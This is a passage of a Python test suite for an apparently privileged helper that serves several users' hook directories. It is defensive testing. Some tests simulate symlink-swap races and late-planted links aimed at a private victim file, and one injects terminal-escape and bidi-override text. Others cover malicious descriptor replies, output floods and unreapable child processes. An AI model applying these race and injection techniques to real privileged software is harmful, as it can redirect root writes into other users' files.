            swap(made)
            return made
        with mock.patch.object(os, "geteuid", return_value=os.geteuid()), \
                mock.patch.object(helper, "doctor_identity",
                                  return_value={"user": os.geteuid(), "group": os.getegid()}), \
                mock.patch.object(helper.tempfile, "mkdtemp", mkdtemp), \
                mock.patch.object(helper, "run_command",
                                  mock.Mock(side_effect=AssertionError("ran"))):
            return self.events()

    def victim(self):
        """A directory and a file in it only their owner can read."""
        directory = os.path.join(self.root, "victim")
        os.mkdir(directory, 0o700)
        path = os.path.join(directory, "config.toml")
        with open(path, "w") as handle:
            handle.write("keep\n")
        os.chmod(path, 0o600)
        return directory, path

    def assert_untouched(self, directory, path):
        self.assertEqual(stat.S_IMODE(os.stat(directory).st_mode), 0o700)
        self.assertEqual(stat.S_IMODE(os.stat(path).st_mode), 0o600)
        self.assertEqual(os.listdir(directory), ["config.toml"])
        with open(path) as handle:
            self.assertEqual(handle.read(), "keep\n")

    def test_a_probe_directory_swapped_for_a_link_redirects_nothing(self):
        directory, path = self.victim()

        def swap(made):
            os.rename(made, made + ".aside")
            os.symlink(directory, made)
        result = self.swapped(swap)
        self.assertIsNone(result["events"])
        self.assertTrue(result["error"])
        self.assert_untouched(directory, path)

    def test_a_probe_directory_swapped_for_another_of_roots_opens_nothing(self):
        # Not a link, and owned as the one that was made: whoever owns the
        # directory above both can rename one over the other.
        directory, path = self.victim()
        moved = []

        def swap(made):
            os.rename(made, made + ".aside")
            os.rename(directory, made)
            moved.append(made)
        result = self.swapped(swap)
        self.assertIsNone(result["events"])
        self.assertTrue(result["error"])
        self.assertEqual(stat.S_IMODE(os.stat(moved[0]).st_mode), 0o700)
        with open(os.path.join(moved[0], "config.toml")) as handle:
            self.assertEqual(handle.read(), "keep\n")

    def test_a_probe_config_swapped_for_a_link_redirects_nothing(self):
        directory, path = self.victim()
        # In place before the config is made.
        result = self.swapped(lambda made: os.symlink(path, os.path.join(made, "config.toml")))
        self.assertIsNone(result["events"])
        self.assertTrue(result["error"])
        self.assert_untouched(directory, path)
        # And put there after, before its mode is set.
        real, swaps = os.open, []

        def opened(name, flags, mode=0o777, *, dir_fd=None):
            fd = real(name, flags, mode, dir_fd=dir_fd)
            if os.path.basename(str(name)) == "config.toml" and flags & os.O_CREAT:
                swaps.append(name)
                os.unlink(name, dir_fd=dir_fd)
                os.symlink(path, name, dir_fd=dir_fd)
            return fd
        with mock.patch.object(helper.os, "open", opened):
            result = self.swapped(lambda made: None)
        self.assertEqual(len(swaps), 1)
        self.assertIsNone(result["events"])
        self.assertTrue(result["error"])
        self.assert_untouched(directory, path)

    def test_a_link_put_there_after_the_look_is_not_opened(self):
        # The new directory is seen to be empty, and then it is not. The
        # config is made in it, never opened, so nothing is written through
        # what is there by then.
        directory, path = self.victim()
        real, planted = os.listdir, []

        def listdir(where="."):
            names = real(where)
            if isinstance(where, int) and not names:
                os.symlink(path, "config.toml", dir_fd=where)
                planted.append(where)
            return names
        with mock.patch.object(helper.os, "listdir", listdir):
            result = self.swapped(lambda made: None)
        self.assertEqual(len(planted), 1)
        self.assertIsNone(result["events"])
        self.assertTrue(result["error"])
        self.assert_untouched(directory, path)

    def test_a_probe_directory_swapped_late_never_reaches_doctor(self):
        directory, path = self.victim()
        real = os.fchmod

        def fchmod(fd, mode):
            real(fd, mode)
            for name in os.listdir(self.root):
                if name.startswith("swarmbar-kimi-") and not os.path.islink(os.path.join(self.root, name)):
                    os.rename(os.path.join(self.root, name), os.path.join(self.root, "aside"))
                    os.symlink(directory, os.path.join(self.root, name))
        with mock.patch.object(helper.os, "fchmod", fchmod):
            result = self.swapped(lambda made: None)
        self.assertIsNone(result["events"])
        self.assertTrue(result["error"])
        self.assert_untouched(directory, path)

    def test_no_place_for_the_probe_is_an_answer(self):
        with mock.patch.object(helper.tempfile, "mkdtemp", side_effect=OSError(28, "No space left")):
            result = self.events()
        self.assertIsNone(result["events"])
        self.assertIn("No space left", result["error"])

    def test_root_home_vets_where_the_symlink_itself_lives(self):
        # The realpath is root's alone, but the name it was found by sits in
        # a directory someone else can write, who could point it anywhere.
        real = self.executable(os.path.join(self.root, "sys", "kimi"), "#!/bin/sh\n")
        link = os.path.join(self.bin, "kimi-code")
        os.symlink(real, link)
        runner = mock.Mock(side_effect=AssertionError("ran"))
        trusted = lambda path: path == real or path.startswith(os.path.join(self.root, "sys"))
        with mock.patch.object(os, "geteuid", return_value=0), \
                mock.patch.object(helper, "home_owner", return_value=("root", 0, 0)), \
                mock.patch.object(helper, "root_only_path", side_effect=trusted), \
                mock.patch.object(helper, "run_command", runner):
            result = self.events(link)
        self.assertIsNone(result["events"])
        self.assertIn("will not run", result["error"])
        runner.assert_not_called()

        # A link in a place only root can change, to a build only root can
        # change, still runs.
        root_link = os.path.join(self.root, "sys", "kimi-code")
        os.symlink(real, root_link)
        seen = {}
        with mock.patch.object(os, "geteuid", return_value=0), \
                mock.patch.object(helper, "home_owner", return_value=("root", 0, 0)), \
                mock.patch.object(helper, "root_only_path", side_effect=trusted), \
                mock.patch.object(helper, "run_command", self.recording(seen)):
            self.assertIsNotNone(self.events(root_link)["events"])
        self.assertEqual(seen["argv"][0], real)

    def test_root_home_vets_every_link_in_a_chain(self):
        real = self.executable(os.path.join(self.root, "sys", "kimi"), "#!/bin/sh\n")
        middle = os.path.join(self.bin, "kimi-middle")
        os.symlink(real, middle)
        first = os.path.join(self.root, "sys", "kimi-code")
        os.symlink(middle, first)
        runner = mock.Mock(side_effect=AssertionError("ran"))
        trusted = lambda path: path.startswith(os.path.join(self.root, "sys"))
        with mock.patch.object(os, "geteuid", return_value=0), \
                mock.patch.object(helper, "home_owner", return_value=("root", 0, 0)), \
                mock.patch.object(helper, "root_only_path", side_effect=trusted), \
                mock.patch.object(helper, "run_command", runner):
            self.assertIsNone(self.events(first)["events"])
        runner.assert_not_called()


class StandInStep(object):
    """Takes the place of spawn_step: `act` runs on a thread with its own
    copy of the child's end of the socketpair, as a step child the watched
    user had taken over would."""

    def __init__(self, act):
        self.act = act
        self.thread = None
        self.sock = None

    def __call__(self, owner, kind, directory, child, *held):
        self.sock = child.dup()
        self.thread = threading.Thread(target=self.run)
        self.thread.daemon = True
        self.thread.start()
        return self

    def run(self):
        try:
            self.act(self.sock)
        except OSError:
            pass
        finally:
            self.sock.close()

    def kill(self):
        # Its sends fail from here on, as a dead child's would. macOS
        # refuses SHUT_RDWR once the parent has shut its own writing side.
        for how in (socket.SHUT_RDWR, socket.SHUT_WR):
            try:
                self.sock.shutdown(how)
                return
            except OSError:
                pass

    def wait(self, timeout=None):
        self.thread.join(5)
        return 0


def open_descriptors():
    return len(os.listdir("/dev/fd"))


class StepReplyTests(unittest.TestCase):
    """A step child runs as the home's owner, who may take it over where
    same-uid attach is allowed, so what it hands back is checked rather
    than trusted."""

    def setUp(self):
        self.root = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.root, True)
        self.me = os.geteuid()
        self.owner = ("someone", self.me, os.getegid())
        self.lock = os.path.join(self.root, "hook.lock")
        open(self.lock, "w").close()
        child = mock.patch.object(helper, "STEP_CHILD", True)
        child.start()
        self.addCleanup(child.stop)

    def opened(self, count):
        fds = []
        for index in range(count):
            fds.append(os.open(self.root if index == 0 else self.lock, os.O_RDONLY))
        self.addCleanup(lambda: [os.close(fd) for fd in fds])
        return fds

    def sending(self, fds, data=b"ok"):
        if not fds:
            return StandInStep(lambda sock: sock.sendall(data))
        return StandInStep(lambda sock: socket.send_fds(sock, [data], fds))

    def test_only_the_expected_descriptors_are_kept(self):
        for kind, good in (("prepare", 2), ("bind", 2), ("connect", 1), ("clear", 0)):
            for count in (0, 1, 2, 3, 8):
                if count == good:
                    continue
                fds = self.opened(count)
                before = open_descriptors()
                step = self.sending(fds)
                with mock.patch.object(helper, "spawn_step", step):
                    with self.assertRaises(helper.HookHomeError, msg=(kind, count)):
                        helper.run_as_user(self.owner, kind, self.root)
                step.thread.join(5)
                self.assertEqual(open_descriptors(), before, (kind, count))

    def test_prepare_needs_the_owners_directory_and_lock(self):
        step = self.sending(self.opened(2))
        with mock.patch.object(helper, "spawn_step", step):
            fds = helper.run_as_user(self.owner, "prepare", self.root)
        self.assertEqual(len(fds), 2)
        for fd in fds:
            os.close(fd)
        # The same descriptors for a home someone else owns: root would
        # unlink the socket names in a directory that is not that home's.
        before = open_descriptors()
        step = self.sending(self.opened(2))
        with mock.patch.object(helper.os, "geteuid", return_value=0), \
                mock.patch.object(helper, "spawn_step", step):
            with self.assertRaises(helper.HookHomeError):
                helper.run_as_user(("other", self.me + 1, 0), "prepare", self.root)
        step.thread.join(5)
        self.assertEqual(open_descriptors(), before + 2)
        # Swapped, or not a directory and a file at all.
        for kind, fds in (("prepare", list(reversed(self.opened(2)))),
                          ("bind", self.opened(2)), ("connect", self.opened(1))):
            step = self.sending(fds)
            with mock.patch.object(helper, "spawn_step", step):
                with self.assertRaises(helper.HookHomeError, msg=kind):
                    helper.run_as_user(self.owner, kind, self.root)

    def test_sockets_must_be_unix_stream_sockets(self):
        listener = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        datagram = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM)
        self.addCleanup(listener.close)
        self.addCleanup(datagram.close)
        step = self.sending([listener.fileno()])
        with mock.patch.object(helper, "spawn_step", step):
            fds = helper.run_as_user(self.owner, "connect", self.root)
        os.close(fds[0])
        step = self.sending([datagram.fileno()])
        with mock.patch.object(helper, "spawn_step", step):
            with self.assertRaises(helper.HookHomeError):
                helper.run_as_user(self.owner, "connect", self.root)

    def test_what_a_step_says_went_wrong_is_inert(self):
        said = "error:\x1b[2J\nok\u202e" + "x" * 3000
        step = StandInStep(lambda sock: sock.sendall(said.encode("utf-8")))
        with mock.patch.object(helper, "spawn_step", step):
            with self.assertRaises(helper.HookHomeError) as raised:
                helper.run_as_user(self.owner, "prepare", self.root)
        text = str(raised.exception)
        self.assertTrue(text.isprintable(), repr(text))
        self.assertTrue(text.startswith("\\x1b[2J"), text[:40])
        self.assertLess(len(text), 1200)

    def test_one_failing_home_never_stops_the_rest(self):
        started = []

        def start(hub):
            started.append(hub.home)
            if hub.home == "/h/a":
                raise ValueError("not enough values to unpack")
        relay = helper.HookRelay(emit=EventSink())
        with mock.patch.object(helper, "hook_homes", return_value=["/h/a", "/h/b"]), \
                mock.patch.object(helper, "home_owner", return_value=self.owner), \
                mock.patch.object(helper.HookHome, "start", start), \
                mock.patch.object(helper.HookHome, "close", lambda hub: None):
            try:
                warnings = relay.refresh()
                self.assertEqual(started, ["/h/a", "/h/b"])
                self.assertEqual(list(relay.hubs), ["/h/b"])
                self.assertTrue(any("/h/a" in warning for warning in warnings), warnings)
            finally:
                relay.close()

    def test_a_job_is_whole_without_the_end_of_its_stream(self):
        # macOS has a reader miss that a few times in a hundred thousand. A
        # child that waited for it had the whole of a write in hand, and the
        # write failed thirty seconds later.
        path = os.path.join(os.path.realpath(self.root), ".claude", "settings.json")
        with mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": os.path.dirname(os.path.dirname(path))}), \
                mock.patch.object(socket.socket, "shutdown", lambda sock, how: None), \
                mock.patch.object(helper, "FILE_STEP_SECONDS", 20):
            began = time.monotonic()
            result = helper.write_file({"path": path, "content_b64": encoded("x" * 300000),
                                        "expect_sha256": "absent", "mode": 0o600})
        self.assertEqual(result, {"ok": True, "written": True, "backup": None})
        self.assertLess(time.monotonic() - began, 19)
        self.assertEqual(os.path.getsize(path), 300000)

    def test_a_child_that_has_answered_may_be_gone_at_once(self):
        # It knows its job is whole as soon as it has it, so this side may
        # find it gone whatever it does next.
        step = StandInStep(lambda sock: (helper._STEPS["read_job"](sock),
                                         sock.sendall(b'{"ok": true, "removed": true}')))
        real = socket.socket.sendall

        def sendall(sock, data):
            real(sock, data)
            if threading.current_thread() is not step.thread:
                step.thread.join(5)
        with mock.patch.object(helper, "spawn_step", step), \
                mock.patch.object(socket.socket, "sendall", sendall):
            self.assertEqual(helper.run_file_step(self.owner, "remove", {"path": "/x"}),
                             {"ok": True, "removed": True})

    def test_a_job_cut_short_or_too_long_is_refused(self):
        job = b'{"path": "/x"}'
        for sent, limit, expected in ((len(job).to_bytes(8, "big") + job, 64, {"path": "/x"}),
                                      (len(job).to_bytes(8, "big") + job, len(job) - 1, "job too large"),
                                      ((1 << 60).to_bytes(8, "big") + job, 64, "job too large"),
                                      ((len(job) + 1).to_bytes(8, "big") + job, 64, "job cut short"),
                                      (b"\0\0", 64, "job cut short"), (b"", 64, "job cut short")):
            left, right = socket.socketpair()
            right.settimeout(20)
            with left, right, mock.patch.dict(helper._STEPS, {"MAX_JOB_BYTES": limit}):
                left.sendall(sent)
                left.close()
                try:
                    found = helper._STEPS["read_job"](right)
                except helper.StepError as error:
                    found = str(error)
            self.assertEqual(found, expected, sent)

    def test_a_file_step_reply_is_bounded_in_size(self):
        sent = []

        def flood(sock):
            sock.recv(65536)
            # Bounded only so the test itself ends, whatever the helper does.
            for _ in range(1024):
                sock.sendall(b"x" * 65536)
                sent.append(65536)
        step = StandInStep(flood)
        began = time.monotonic()
        with mock.patch.object(helper, "spawn_step", step):
            result = helper.run_file_step(self.owner, "write", {"path": "/x"})
        self.assertFalse(result["ok"])
        self.assertLess(time.monotonic() - began, 10)
        step.thread.join(5)
        self.assertFalse(step.thread.is_alive())
        self.assertLess(sum(sent), 16 * 1024 * 1024)

    def test_a_file_step_reply_is_bounded_in_time(self):
        # A trickle never trips the per-read timeout.
        def trickle(sock):
            sock.recv(65536)
            for _ in range(160):
                sock.sendall(b" ")
                time.sleep(0.05)
        step = StandInStep(trickle)
        began = time.monotonic()
        with mock.patch.object(helper, "FILE_STEP_SECONDS", 1), \
                mock.patch.object(helper, "spawn_step", step):
            result = helper.run_file_step(self.owner, "write", {"path": "/x"})
        self.assertFalse(result["ok"])
        self.assertLess(time.monotonic() - began, 4)


class WaitedForever(BaseException):
    """A wait with no limit for a child that never goes. It would hang the
    helper, and so the tests; this fails them instead, and no `except
    Exception` on the way can take it for one home's own error."""


class Unreapable(subprocess.Popen):
    """A real child whose end is never seen. SIGKILL alone does not end the
    wait for a child: one whose user traces it, or whose files sit on that
    user's own stopped FUSE filesystem, stays until they let go."""

    started = []
    held = True

    def __init__(self, *args, **kwargs):
        super(Unreapable, self).__init__(*args, **kwargs)
        Unreapable.started.append(self)

    def poll(self):
        return None if self.held else super(Unreapable, self).poll()

    def wait(self, timeout=None):
        if not self.held:
            return super(Unreapable, self).wait(timeout)
        if timeout is None:
            raise WaitedForever()
        raise subprocess.TimeoutExpired(self.args, timeout)

    @classmethod
    def let_go(cls):
        """Everyone holding one of them up stops."""
        for child in cls.started:
            child.held = False
            child.kill()
            child.wait(10)
        cls.started = []


class StoppedBeforeExec(subprocess.Popen):
    """A real child stopped after the fork and before it runs its program.
    Between the two it already has its user's uid, so that user may stop it
    there, and Popen returns only once the program has been reached."""

    made = []

    def __init__(self, *args, **kwargs):
        StoppedBeforeExec.made.append(self)
        for name in ("user", "group", "extra_groups"):
            kwargs.pop(name, None)
        kwargs["preexec_fn"] = lambda: os.kill(os.getpid(), signal.SIGSTOP)
        super(StoppedBeforeExec, self).__init__(*args, **kwargs)

    @classmethod
    def clean_up(cls):
        for child in cls.made:
            pid = getattr(child, "pid", None)
            if pid and child.returncode is None:
                try:
                    os.kill(pid, signal.SIGKILL)
                except OSError:
                    pass
        cls.made = []


class NeverStarts(subprocess.Popen):
    """A child whose start does not come back even once it is killed, as one
    reading its program off a filesystem that stopped answering."""

    gate = None

    def __init__(self, *args, **kwargs):
        NeverStarts.gate.wait(30)
        raise OSError("gone")


class StuckStep(object):
    """Takes the place of spawn_step for the homes in `stuck`: a step child
    that never answers and, once killed, is never reaped either. A step for
    any other home is done here, and its child has already ended."""

    def __init__(self, *stuck):
        self.stuck = stuck
        self.children = []
        self.ended = False

    def __call__(self, owner, kind, directory, child, *held):
        if not any(directory.startswith(home + "/") for home in self.stuck):
            fds = helper.STEP_BY_KIND[kind](directory, helper._UMASK_LOCK)
            socket.send_fds(child, [b"ok"], fds)
            for fd in fds:
                os.close(fd)
            return mock.Mock(wait=lambda timeout=None: 0)
        self.children.append(child.dup())
        return self

    def close(self):
        for child in self.children:
            child.close()

    def kill(self):
        pass

    def poll(self):
        return -9 if self.ended else None

    def wait(self, timeout=None):
        if self.ended:
            return -9
        if timeout is None:
            raise WaitedForever()
        raise subprocess.TimeoutExpired("step", timeout)


class UnreapedChildTests(unittest.TestCase):
    """A child that runs as another user is that user's to hold up: traced,
    or reading files off their own stopped filesystem, it cannot be reaped
    even once it is killed. One root helper serves every user from one
    request loop, so no wait for a child may be without limit."""

    def setUp(self):
        self.base = os.path.realpath(tempfile.mkdtemp(dir="/tmp", prefix="sbr-"))
        self.addCleanup(shutil.rmtree, self.base, True)
        self.homes = []
        for name in ("a", "b"):
            home = os.path.join(self.base, name)
            os.makedirs(os.path.join(home, ".swarmbar"))
            open(os.path.join(home, ".swarmbar", "swarmbar-remote-hook.sh"), "w").close()
            self.homes.append(home)
        self.a, self.b = self.homes
        for patch in (
                mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": ":".join(self.homes)}),
                mock.patch.object(helper, "STEP_CHILD", True),
                mock.patch.object(helper, "USER_STEP_SECONDS", 0.2),
                mock.patch.object(helper, "REAP_SECONDS", 0.05),
                mock.patch.object(helper, "SERVE_POLL_SECONDS", 0.05),
                mock.patch.object(helper, "LOCK_RETRY_SECONDS", 0.05),
                mock.patch.object(helper, "agent_processes", return_value=[]),
                mock.patch.dict(helper._UNREAPED, clear=True)):
            patch.start()
            self.addCleanup(patch.stop)

    def stick(self, *homes):
        steps = StuckStep(*homes)
        self.addCleanup(steps.close)
        spawn = mock.patch.object(helper, "spawn_step", steps)
        spawn.start()
        self.addCleanup(spawn.stop)
        return steps

    def relay(self):
        relay = helper.HookRelay(emit=EventSink())
        self.addCleanup(relay.close)
        return relay

    def give_steps_time(self):
        """For a test in which no step is stuck. A step is a process of its
        own, and a busy machine takes longer to start one than setUp allows."""
        patch = mock.patch.object(helper, "USER_STEP_SECONDS", 10)
        patch.start()
        self.addCleanup(patch.stop)

    def test_a_command_past_its_time_is_never_waited_for_without_limit(self):
        self.addCleanup(Unreapable.let_go)
        for options in ({}, {"input": b"x"}, {"output_limit": 1024}, {"start_new_session": True},
                        {"start_new_session": True, "output_limit": 1024},
                        {"start_new_session": True, "env": {"PATH": "/usr/bin:/bin"}}):
            helper._UNREAPED.clear()
            with mock.patch.object(subprocess, "Popen", Unreapable):
                began = time.monotonic()
                with self.assertRaises(subprocess.TimeoutExpired, msg=options):
                    helper.run_command(["/bin/sh", "-c", "sleep 20"], timeout=0.2, **options)
            self.assertLess(time.monotonic() - began, 10, options)

    def test_a_command_over_its_output_is_never_waited_for_without_limit(self):
        self.addCleanup(Unreapable.let_go)
        flood = ["/bin/sh", "-c", "while :; do echo xxxxxxxxxxxxxxxx; done"]
        for options in ({}, {"start_new_session": True}):
            helper._UNREAPED.clear()
            with mock.patch.object(subprocess, "Popen", Unreapable):
                with self.assertRaises(helper.OutputTooLarge, msg=options):
                    helper.run_command(flood, timeout=10, output_limit=4096, **options)

    def test_a_command_whose_children_stay_is_refused_not_piled_up(self):
        self.addCleanup(Unreapable.let_go)
        with mock.patch.object(subprocess, "Popen", Unreapable):
            for _ in range(helper.MAX_UNREAPED + 3):
                with self.assertRaises(subprocess.SubprocessError):
                    helper.run_command(["/bin/sh", "-c", "sleep 20"], timeout=0.05)
            self.assertEqual(len(Unreapable.started), helper.MAX_UNREAPED)
            # Counted by whose child it is and by program: another user's
            # children, and this user's other programs, still start.
            for argv, options in ((["/bin/sh", "-c", "sleep 20"], {"charge": 4242}),
                                  (["/bin/sleep", "20"], {})):
                before = len(Unreapable.started)
                with self.assertRaises(subprocess.TimeoutExpired):
                    helper.run_command(argv, timeout=0.05, **options)
                self.assertEqual(len(Unreapable.started), before + 1, argv)
        # Once they are gone they are reaped by whatever starts the next.
        Unreapable.let_go()
        self.assertEqual(helper.run_command(["/bin/sh", "-c", "echo hi"], timeout=5).stdout, b"hi\n")
        self.assertEqual(sum(len(left) for left in helper._UNREAPED.values()), 0)

    def within(self, seconds, work):
        """What work() raised, once it has come back in `seconds`."""
        raised = []

        def run():
            try:
                work()
            except BaseException as error:
                raised.append(error)
        thread = threading.Thread(target=run)
        thread.daemon = True
        thread.start()
        thread.join(seconds)
        self.assertFalse(thread.is_alive(), "still waiting for the child to start")
        return raised[0] if raised else None

    def test_a_child_stopped_before_its_program_is_not_waited_for(self):
        self.addCleanup(StoppedBeforeExec.clean_up)
        me = os.geteuid()
        with mock.patch.object(subprocess, "Popen", StoppedBeforeExec), \
                mock.patch.object(helper, "USER_STEP_SECONDS", 1), \
                mock.patch.object(helper, "REAP_SECONDS", 10):
            error = self.within(20, lambda: helper.run_command(["/bin/echo", "x"], timeout=1, user=me))
            self.assertIsInstance(error, subprocess.SubprocessError)
            # A step child too, which only root starts as somebody else.
            left, right = socket.socketpair()
            self.addCleanup(left.close)
            self.addCleanup(right.close)
            with mock.patch.object(helper.os, "geteuid", return_value=0):
                error = self.within(20, lambda: helper.spawn_step(("a", me, os.getegid()), "prepare",
                                                                  self.a + "/.swarmbar", right))
            self.assertIsInstance(error, subprocess.SubprocessError)
            # Its message goes to the Mac and must not carry the step's source.
            self.assertLess(len(str(error)), 200)
        # Killed, it went, so nothing is left behind.
        self.assertEqual([child.returncode for child in StoppedBeforeExec.made], [-9, -9])
        self.assertEqual(helper._UNREAPED, {})

    def test_a_child_that_never_starts_is_counted_as_one_left_behind(self):
        NeverStarts.gate = threading.Event()
        self.addCleanup(NeverStarts.gate.set)
        me, tries = os.geteuid(), []

        def attempt():
            tries.append(1)
            helper.run_command(["/bin/echo", "x"], timeout=0.05, user=me)
        with mock.patch.object(subprocess, "Popen", NeverStarts):
            for _ in range(helper.MAX_UNREAPED + 2):
                self.assertIsInstance(self.within(5, attempt), subprocess.SubprocessError)
        self.assertEqual(helper.unreaped((me, "echo")), helper.MAX_UNREAPED)
        NeverStarts.gate.set()
        self.assertTrue(wait_until(lambda: helper.unreaped((me, "echo")) == 0))
        self.assertEqual(helper.run_command(["/bin/echo", "x"], timeout=5, user=me).stdout, b"x\n")

    def test_a_late_start_never_passes_on_somebody_elses_descriptor(self):
        # The caller closes its end as soon as the start is given up on. A
        # child forked after that must still get the socket that was meant
        # for it, never whatever has been given the same number since.
        gate, passed = threading.Event(), []
        self.addCleanup(gate.set)

        class Late(subprocess.Popen):
            def __init__(self, argv, **options):
                gate.wait(30)
                (fd,) = options["pass_fds"]
                passed.append((os.fstat(fd), argv[-1] == str(fd)))
                raise OSError("recorded")
        left, right = socket.socketpair()
        self.addCleanup(left.close)
        meant, number = os.fstat(right.fileno()), right.fileno()
        with mock.patch.object(subprocess, "Popen", Late), \
                mock.patch.object(helper, "USER_STEP_SECONDS", 0.05), \
                mock.patch.object(helper.os, "geteuid", return_value=0):
            with self.assertRaises(subprocess.SubprocessError):
                helper.spawn_step(("a", 1500, 1500), "prepare", "/home/a/.swarmbar", right)
            right.close()
            # Somebody else's, under the number that was free again.
            others = [os.open(self.base, os.O_RDONLY)]
            while number not in others and len(others) < 64:
                others.append(os.open(self.base, os.O_RDONLY))
            self.addCleanup(lambda: [os.close(fd) for fd in others])
            self.assertIn(number, others)
            before = open_descriptors()
            gate.set()
            self.assertTrue(wait_until(lambda: passed, 10))
            self.assertTrue(wait_until(lambda: open_descriptors() == before - 1, 10))
        ((info, named),) = passed
        self.assertEqual((info.st_dev, info.st_ino), (meant.st_dev, meant.st_ino))
        self.assertTrue(named)

    def test_a_program_that_cannot_run_as_the_user_is_still_an_oserror(self):
        with self.assertRaises(FileNotFoundError):
            helper.run_command([os.path.join(self.base, "missing")], user=os.geteuid())

    def test_one_homes_stuck_step_leaves_every_other_home_served(self):
        steps = self.stick(self.a)
        relay = self.relay()
        warnings = relay.refresh()
        self.assertEqual(list(relay.hubs), [self.b])
        self.assertTrue([w for w in warnings if self.a in w and "unavailable" in w], warnings)
        self.assertFalse([w for w in warnings if self.b in w], warnings)
        client = post_hook(self.b, "Stop", {"session_id": "s"})
        self.addCleanup(client.close)
        self.assertEqual(read_response(client, timeout=20)[2], {})
        # Every snapshot tries the home again. The children it leaves behind
        # are bounded, and past the bound none is started.
        for _ in range(helper.MAX_UNREAPED + 5):
            warnings = relay.refresh()
            self.assertTrue([w for w in warnings if self.a in w and "unavailable" in w], warnings)
        self.assertEqual(len(steps.children), helper.MAX_UNREAPED)
        # Once its user lets go the home is served again.
        steps.ended, steps.stuck = True, ()
        self.assertEqual(relay.refresh(), [])
        self.assertEqual(sorted(relay.hubs), [self.a, self.b])

    def test_a_step_that_answers_and_then_stays_is_left_behind(self):
        # Its work is done and its answer counts. Its end is still its
        # user's to hold up, and was waited for on the same thread.
        class Stays(StandInStep):
            def poll(self):
                return None

            def wait(self, timeout=None):
                if timeout is None:
                    raise WaitedForever()
                raise subprocess.TimeoutExpired("step", timeout)
        owner, directory = helper.home_owner(self.a), self.a + "/.swarmbar"

        def prepare(sock):
            fds = helper.STEP_BY_KIND["prepare"](directory, helper._UMASK_LOCK)
            socket.send_fds(sock, [b"ok"], fds)
            for fd in fds:
                os.close(fd)

        def write(sock):
            helper._STEPS["read_job"](sock)
            sock.sendall(b'{"ok": true, "written": true, "backup": null}')
        with mock.patch.object(helper, "spawn_step", Stays(prepare)):
            fds = helper.run_as_user(owner, "prepare", directory)
        for fd in fds:
            os.close(fd)
        self.assertEqual(len(fds), 2)
        with mock.patch.object(helper, "spawn_step", Stays(write)):
            self.assertEqual(helper.run_file_step(owner, "write", {"target": self.a + "/x"}),
                             {"ok": True, "written": True, "backup": None})
        self.assertEqual(helper.unreaped((owner[1], helper.STEP_NAME)), 2)

    def test_a_stuck_file_step_is_an_error_for_its_home_only(self):
        # A file job's child is told no directory, so these go by the owner.
        theirs, real = StuckStep(self.a), helper.spawn_step
        self.addCleanup(theirs.close)

        def spawn(owner, kind, directory, child):
            if owner[0] == "a":
                return theirs(owner, kind, self.a + "/", child)
            return real(owner, kind, directory, child)

        def write(home):
            path = os.path.join(home, ".claude", "settings.json")
            if not os.path.exists(path):
                os.makedirs(os.path.dirname(path))
                with open(path, "w") as handle:
                    handle.write("{}\n")
            return helper.write_file({"path": path, "content_b64": encoded("x\n"),
                                      "expect_sha256": sha("{}\n"), "mode": 0o644})
        with mock.patch.object(helper, "spawn_step", spawn), \
                mock.patch.object(helper, "home_owner", side_effect=lambda home: (
                    os.path.basename(home), os.geteuid(), os.getegid())):
            with mock.patch.object(helper, "FILE_STEP_SECONDS", 0.2):
                for _ in range(helper.MAX_UNREAPED + 3):
                    self.assertFalse(write(self.a)["ok"])
            self.assertEqual(len(theirs.children), helper.MAX_UNREAPED)
            # Two homes of one owner here; of two owners, each has its own.
            helper._UNREAPED.clear()
            self.assertEqual(write(self.b)["written"], True)

    def requests(self, relay, *requests):
        """The replies serve_requests gives, by id."""
        out = EventSink()
        with mock.patch.object(helper, "_OUT", out):
            helper.serve_requests(io.StringIO("".join(json.dumps(r) + "\n" for r in requests)), relay)
        return dict((event["id"], event) for event in out.events if "id" in event)

    def test_requests_are_answered_whatever_one_homes_children_do(self):
        self.stick(self.a)
        replies = self.requests(self.relay(), {"id": 1, "cmd": "snapshot"}, {"id": 2, "cmd": "ping"},
                                {"id": 3, "cmd": "snapshot"})
        self.assertEqual(sorted(replies), [1, 2, 3])
        for request in (1, 3):
            self.assertTrue(replies[request]["ok"])
            self.assertTrue([w for w in replies[request]["warnings"] if self.a in w])

    def test_a_refresh_that_never_ends_holds_up_no_request(self):
        # Homes are set up one after another. However long one takes, and
        # whatever else in it can stall, a request waits only so long.
        self.give_steps_time()
        gate = threading.Event()
        self.addCleanup(gate.set)
        relay, runs = self.relay(), []
        real = relay.refresh

        def refresh():
            runs.append(1)
            gate.wait(20)
            return real()
        with mock.patch.object(relay, "refresh", refresh), \
                mock.patch.object(helper, "REFRESH_SECONDS", 0.1):
            began = time.monotonic()
            replies = self.requests(relay, {"id": 1, "cmd": "snapshot"}, {"id": 2, "cmd": "ping"},
                                    {"id": 3, "cmd": "snapshot"})
            self.assertLess(time.monotonic() - began, 5)
            self.assertEqual(sorted(replies), [1, 2, 3])
            for request in (1, 3):
                self.assertTrue([w for w in replies[request]["warnings"] if "still being set up" in w],
                                replies[request]["warnings"])
            # The one already running is waited for, never joined by another.
            self.assertEqual(len(runs), 1)
            gate.set()
        with mock.patch.object(relay, "refresh", real):
            replies = self.requests(relay, {"id": 4, "cmd": "snapshot"})
        self.assertEqual([w for w in replies[4]["warnings"] if "hook" in w], [])
        self.assertEqual(sorted(relay.hubs), self.homes)

    def test_what_a_slow_refresh_had_to_say_is_said_by_the_next_snapshot(self):
        # One home's owner can make every refresh outlast the snapshot it
        # began in, by stopping their own step. What went wrong in any other
        # home, and how many events were lost, went unsaid with it.
        relay, runs = self.relay(), []
        said = [["dropped 7 hook events", "no space in /home/b"], ["no space in /home/b"],
                ["no space in /home/b", "no space in /home/c"], []]
        gates = [threading.Event() for _ in said]
        for gate in gates:
            self.addCleanup(gate.set)

        def refresh():
            runs.append(1)
            run = len(runs) - 1
            gates[run].wait(20)
            return said[run]

        def ends(run):
            gates[run].set()
            self.assertTrue(helper.settle_refresh(relay, 10))
        with mock.patch.object(relay, "refresh", refresh), \
                mock.patch.object(helper, "REFRESH_SECONDS", 0.05):
            self.assertEqual(helper.refresh_hooks(relay), ["hook sockets are still being set up"])
            # Still at it, so there is nothing yet to say of how it went.
            self.assertEqual(helper.refresh_hooks(relay), ["hook sockets are still being set up"])
            ends(0)
